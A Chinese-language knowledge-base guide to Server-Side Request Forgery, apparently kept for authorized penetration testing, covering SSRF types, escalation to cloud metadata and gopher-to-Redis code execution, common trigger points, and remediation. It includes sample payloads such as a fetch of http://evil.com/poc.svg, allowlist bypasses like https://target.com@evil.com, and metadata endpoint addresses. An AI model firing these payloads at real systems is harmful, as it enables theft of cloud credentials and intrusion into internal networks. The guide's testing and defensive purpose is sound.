# SSRF 完全指南 (kb/ssrf-guide.md)

> 源:Nishith K (@busk3r)《Server Side Request Forgery》(40 页公开讲义)。
> 与 kb/vuln-gotchas.md SSRF 行、kb/aws-pentest.md(元数据面)互补:本篇是
> SSRF 的完整攻击面地图与验证流程。

## 两种类型
- **Basic**:响应直接回显给攻击者 — 易识别
- **Blind**:响应不可见 — 检测靠**响应时间差**或 **OOB**(带外回调,如 Burp Collaborator)

## 利用升级链(从 SSRF 出发)
1. **SSRF → Reflected XSS**:让服务器抓取外部站点上的恶意 SVG/HTML(如
   `?url=http://evil.com/poc.svg`),内容以 text/html 呈现给用户
2. **暴露内网**:探测 10.0.0.0/8、127.0.0.1、172.16.0.0/12、192.168.0.0/16 的服务
   (⚠️ 授权环境仅少量探针;批量内网扫描 = 越界)
3. **服务发现/端口扫描**:按响应时间差判断端口开闭(⚠️ 同上,限单点验证)
4. **云元数据**:各云的 metadata 端点清单(jhaddix gist 收录 AWS/GCP/Azure/…);
   证明 = 返回凭证响应体(kb/aws-pentest.md SSRF 行)
5. **Pivoting**:gopher:// 协议向 Redis 队列推任务 → RCE(证明原语即止,
   不实际接管)

## 常见 SSRF 触发点
Webhooks、PDF 生成器(HTML→PDF 渲染器)、URL 预览(聊天/文档)、文件导入、
头像/图片 URL 抓取、"从 URL 导入"功能 — 凡是**服务器替你发请求**的功能都检查。

## 绕过(黑名单/白名单)
- 黑名单:IP 十进制/八进制/十六进制变体、DNS 重绑定、重定向跳转、短链、
  `localtest.me` 类解析到 127.0.0.1 的公网域、`0.0.0.0`/`[::]`、`169.254.169.254`
  的变体(如 `metadata.google.internal` 内部域名)
- 白名单:子域通配绕过(`target.com.evil.com` — 危险字符串拼接解析)、
  `@` 符号混淆(`https://target.com@evil.com`)、开放重定向链
- 白帽纪律:绕过验证只做**单次探测证明可达**(响应差异/OOB 一次回调),
  不做内网横向。

## Remediation(报告修复段可直接引用)
1. 出口白名单(域名/协议双白名单),拒绝重定向跟随
2. 禁用 gopher/dict/file 等危险 scheme
3. 元数据端点:v2 要求(云厂商 token header)
4. 网络分段:出网请求走独立代理,内网不可达
5. 统一 URL 解析库,防解析器差异(confused deputy)

## 与 kb/ 的连接
- 盲 SSRF 的 OOB 证明 → kb/vuln-gotchas.md SSRF 行"必须展示入站请求"
- 云元数据 → kb/aws-pentest.md
- PDF 生成器触发点 → kb/file-upload.md(PDF 上传类)反向应用
